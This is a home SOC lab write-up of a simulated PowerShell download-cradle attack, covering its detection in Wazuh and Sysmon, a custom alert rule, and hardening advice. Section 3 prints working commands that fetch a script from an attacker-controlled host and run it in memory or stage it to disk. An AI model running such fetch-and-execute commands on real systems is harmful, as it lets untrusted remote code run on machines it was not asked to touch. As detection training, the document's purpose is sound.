# Scenario 3: PowerShell Download Cradle (T1059.001 + T1105)

**Date:** 2026-11-25 / 26 (+03) · **Author:** Qousai Aljifri · **Lab:** SOC Home Lab (soclab.local)
> Repo path: scenarios/03-powershell-download-cradle.md · Kill chain step 3 of 5

## 1. Summary

Building on Scenario 2, where the attacker gained an RDP foothold as the local user `victim` on WS01, I simulated a PowerShell download cradle (T1059.001) to stage attacker tooling on the host, pulled from KALI over HTTP (T1105). The network IDS (Snort) raised no alert for the transfer, but host telemetry caught it: PowerShell Script Block Logging (event 4104, Wazuh rules 91816/91837) recorded the full script, and Sysmon event 3 recorded the outbound connection to the attacker.

Because Wazuh escalated that connection only for specific ports, I wrote a custom rule (100300, level 12) that alerts on any PowerShell connection leaving the corporate LAN, and validated it live. As a result, the attacker obtained working tooling on WS01 under a normal-user context — the starting point for privilege escalation in Scenario 4.

## 2. Environment

The attacker controls KALI (10.10.99.10) on a separate, untrusted network segment (ATTACKER, 10.10.99.0/24) that can reach the corporate LAN through the pfSense firewall (FW01). Snort monitors both FW01 interfaces in IDS mode (alert only, no blocking). All five scenarios are one continuous intrusion by the same attacker; each scenario starts from what the attacker gained in the previous one. Configuration changes I made to enable a scenario are labeled **Lab setup** and are not attacker activity.

| Role | Host | IP | Notes |
|---|---|---|---|
| Attacker | KALI | 10.10.99.10 | ATTACKER network; tool host (`python3 -m http.server 80`, `/tmp/webroot/recon.ps1`) |
| Target / compromised | WS01 | 10.10.10.21 | Windows 11 Enterprise LTSC, domain-joined; attacker in `victim` RDP session |
| Sensors | FW01 (Snort IDS), SIEM01 (Wazuh) | 10.10.10.1 / 10.10.10.50 | Snort alert-only on LAN + ATTACKER; Wazuh + Sysmon forwarded to SIEM01 |
| DC | DC01 | 10.10.10.10 | soclab.local; needed for `ahmed` domain logon |

**Lab setup for this scenario:**
- I logged the domain user `ahmed` into WS01 interactively at the console and **locked** the session (not signed out), so his credentials remain resident in LSASS for Scenario 4 (Decision 2).
- I verified the built-in `Administrator` account on WS01 is `Enabled: False` (Windows 11 default), confirming the attacker could not have used it in Scenario 2 (Decision 6).
- The `victim` RDP session and the KALI web server are attacker infrastructure, not Lab setup.

## 3. Attack

At ~17:41 (+03) I connected from KALI to WS01 over RDP as `victim`:

```
xfreerdp3 /u:victim /p:*** /v:10.10.10.21 /cert:ignore +clipboard /dynamic-resolution
```

FreeRDP's Kerberos attempt failed (no default realm) and fell back to NTLM, which is expected for a local account. Because `ahmed` held the console session, Windows prompted "Another user is signed in"; I continued, which disconnected `ahmed` while keeping his session (and LSASS credentials) alive.

On KALI I hosted a benign recon script at `http://10.10.99.10/recon.ps1` via `python3 -m http.server 80`. The script is deliberately harmless (`whoami`, `ipconfig`, `Get-LocalUser`) to exercise the technique and its detection without damaging the lab.

At **17:46:31 (+03)**, inside the victim session, I ran the download cradle:

```
IEX (New-Object Net.WebClient).DownloadString('http://10.10.99.10/recon.ps1')
```

The script executed in memory and printed `[+] recon.ps1 executed in-memory on WS01`. At **17:47:00 (+03)** I staged the same tool to disk:

```
Invoke-WebRequest -Uri http://10.10.99.10/recon.ps1 -OutFile C:\Users\Public\recon.ps1
```

Both commands ran as the non-admin `victim`. KALI's web server logged two `GET /recon.ps1 … 200` responses from 10.10.10.21 at 17:46:31 and 17:47:00. From the attacker's perspective, the result was attacker-controlled code running on WS01 plus a tool written to a world-readable path — all under a normal user, carried into Scenario 4.

## 4. Detection

**Snort (IDS, both interfaces) — no detection.** Snort generated no alert for the download on either the LAN or ATTACKER interface. The only Snort activity in the window was `http_inspect` false positives (`120:3` / `120:18`) from DC01 `:88` (Kerberos, newly introduced by the `ahmed`/`victim` logons) and SIEM01 `:8000` (Velociraptor, previously known). A plain HTTP GET of a `.ps1` matched no enabled signature.

**Wazuh — PowerShell Script Block Logging (4104).** The cradle and the downloaded script were captured as event 4104 (PowerShell/Operational) and matched rules 91816 and 91837 (level 4). The alert contained the full `recon.ps1` scriptBlockText, directly proving in-memory execution.

**Wazuh — process creation (4688).** `powershell.exe` creation was logged with command line and matched rule 67027 (level 3).

**Wazuh — file drop (Sysmon 11).** Rule 92213 (level 15, "Executable file dropped…") fired, but these level-15 alerts include false positives (see Section 5).

**Sysmon event 3 (host).** On WS01 the Sysmon Operational log recorded `powershell.exe` (PID 11436, WS01\victim) connecting to 10.10.99.10:80 (http, tcp) at 14:46:30 and 14:47:00 UTC (= 17:46:30 / 17:47:00 +03). Wazuh's base rule 92101 ("Powershell process communicating over TCP") matched at level 0, so nothing surfaced in the dashboard until I added rule 100300 (Section 5).

**External corroboration.** KALI's http.server log showed the two GETs at 17:46:31 and 17:47:00.

Net: the network sensor missed the stage; host telemetry detected it — the defining signature of a download cradle (quiet on the wire, loud on the endpoint).

## 5. Investigation & Findings

**The missing network event was a permissions artifact, not a gap.** From the `victim` (non-admin) session, `Get-WinEvent` on the Sysmon/Operational log returned "No events were found," which I nearly recorded as a visibility gap. Running the same query from an elevated PowerShell (as lab operator, not the attacker) returned five Sysmon event 3 records, two of which (17:46:30, 17:47:00) matched the attack. Root cause: the Sysmon Operational channel is readable only by Administrators. Lesson applied: verify host telemetry from an admin context or the SIEM — never from the compromised user session.

**92213 is partly false positive.** I opened one of the level-15 alerts: image `C:\WINDOWS\System32\taskhostw.exe`, target `C:\Users\ahmed\AppData\Local\Temp\SDIAG_*\TS_WERQueue.ps1` — a Windows troubleshooting (SDIAG) script, not attacker activity.

**The silent network connection was a severity gap, not a logging gap.** Base rule 92101 matches PowerShell-over-TCP at level 0, and the shipped escalations (92102/92103) only cover ports 135/389. Nothing escalated an outbound connection to the attacker segment. To close this I added custom rule 100300 (level 12), chaining from 92101 and firing when the destination is outside the corporate LAN (negated `10.10.10.0/24`, loopback, link-local). I deliberately did not hard-code the attacker IP, which is unknown in a real incident.

```xml
<rule id="100300" level="12">
  <if_sid>92101</if_sid>
  <field name="win.eventdata.destinationIp" negate="yes" type="pcre2">^(10\.10\.10\.|127\.|::1|169\.254\.)</field>
  <description>PowerShell made an outbound network connection to a host outside the corporate LAN (possible C2 / ingress tool transfer)</description>
  <mitre><id>T1105</id><id>T1071.001</id></mitre>
</rule>
```

**Debugging and validation.** While editing I introduced `XMLERR: Bad attribute closing for 'type'='pcre2'`, which I diagnosed from `ossec.log` and fixed (a missing `<`). Because a rule cannot fire retroactively, I verified it with a positive control: re-running the cradle on 2026-11-26 at 16:44 (+03) made rule 100300 fire at level 12 (16:44:08), confirming end-to-end detection.

## 6. MITRE ATT&CK Mapping

| Tactic | Technique | Detection Strategy | Evidence |
|---|---|---|---|
| Execution (TA0002) | T1059.001 PowerShell | Script Block Logging (4104); process + command-line audit (4688) | Wazuh 91816/91837 @ 17:46:31 (+03); 67027 |
| Command & Control (TA0011) | T1105 Ingress Tool Transfer | Sysmon 3 egress + custom rule 100300; external web-server log | Sysmon 3 → 10.10.99.10:80; Wazuh 100300 (level 12); KALI GET log |
| Command & Control (TA0011) | T1071.001 Application Layer Protocol: Web | same (HTTP transport) | HTTP GET on port 80; rule 100300 mapping |

Sub-technique T1059.001 (PowerShell) is chosen because the evidence is PowerShell-specific; T1105 covers the transfer itself, with T1071.001 for the HTTP channel. All IDs verified on attack.mitre.org.

## 7. Recommendations

| # | Type | Observation | Recommendation | MITRE |
|---|---|---|---|---|
| 1 | Prevent | PowerShell ran arbitrary downloaded code in full language mode | Enforce Constrained Language Mode + application control (WDAC/AppLocker) and signed-script execution policy | M1045, M1038, M1042 |
| 2 | Prevent / Remediate | A workstation reached an untrusted segment on port 80 and pulled a file | Restrict workstation egress via proxy/allowlist; block LAN → ATTACKER at FW01 | M1037, M1030 |
| 3 | Detect | Outbound PowerShell connection was logged at level 0 (silent) | Alert on any script-interpreter egress leaving the corporate LAN (rule 100300) | Detection strategy |
| 4 | Detect | Snort missed a benign `.ps1` over HTTP; host caught it | Prioritize 4104 + Sysmon for interpreters; EDR/AV as backstop | M1049 |
| 5 | Remediate | Rule 92213 produced level-15 false positives from Windows SDIAG | Tune 92213 to exclude known-good diagnostic paths / signed system binaries | M1047 (tuning) |
| 6 | Prevent | World-writable `C:\Users\Public` accepted the tool drop | Monitor/restrict writes of executable & script types to Public/Temp | M1022 |

💡 **Chain-breaker:** execution prevention / code signing (#1) and egress filtering (#2). Either one stops the attacker from obtaining or delivering tooling, which halts Scenarios 4–5 before they begin.

## 8. Lessons Learned

- **IDS visibility ≠ detection.** Snort inspected the traffic but, with no matching signature, produced no alert. Network sensors alone are not sufficient for download cradles.
- **A compromised standard user cannot read the Sysmon Operational log** — host verification must come from an admin context or the SIEM. I nearly logged a false "no telemetry" conclusion from the victim session.
- **A level-0 base rule is a silent detection.** The data existed in Wazuh but never alerted; tuning is not only suppression, it is also escalating the right conditions.
- **Severity is not a verdict.** Rule 92213 fired at level 15 on benign SDIAG scripts — always open the alert before trusting the score.
- **I learned to debug a rule-file XML error from `ossec.log`** (a missing `<`), and to validate a new rule with a positive control rather than assuming it works.
- **Source-scoped tuning does not generalize.** A new `http_inspect` false positive appeared from DC01 `:88` (Kerberos); rule 100100 is keyed on `srcip=10.10.10.50`, so it does not cover it.

## 9. Evidence

### Screenshots (`Organized\phase 5.3\`)

| Screenshot | What it shows |
|---|---|
| `05-s3-02 / 03` | KALI web server serving; `recon.ps1` contents |
| `05-s3-05` | "Other user" takeover prompt on WS01 |
| `05-s3-06` | KALI http.server GET /recon.ps1 ×2 (17:46:31, 17:47:00) |
| `05-s3-07` | Cradle + Invoke-WebRequest executed in victim session |
| `05-s3-08 / 09` | Snort LAN noise; Snort ATTACKER no detection |
| `05-s3-10` | Wazuh 92213 SDIAG false positive |
| `05-s3-11 / 14` | Sysmon 3: powershell.exe → 10.10.99.10:80 |
| `05-s3-15` | Custom rule 100300 in the rules file |
| `05-s3-16 / 17` | Rule 100300 firing at level 12 |
| `05-s3-19` | SHA256 evidence manifest |

### Raw evidence (SHA256)

| File | SHA256 | Contents |
|---|---|---|
| `wazuh-scenario3-alerts.csv` | 61960274CE08F85A0B2478446C594EA3BA65AA2A2EC6ADF717498BF8582ECA70C | Wazuh alerts (100300, 91837/91816, 67027) |
| `local_rules.xml` | E16435788BE988A533E0A1B7824CB9F83A868D9DF8878625B0C638EAE849AB9C | Custom rules (100300 + 100100 + 100200) |
| `kali-http-log.txt` | B7D9B0106766ECA059E165B397FA1AA335440076FEC014C18590D756DF4773F56 | http.server GET log (attack + validation) |

Full set at `evidence\scenario-3\` with `evidence-hashes.txt`. Raw EVTX for this scenario is included in the Phase 5.6 timeline (Hayabusa), `timelines/attack-timeline.md`.
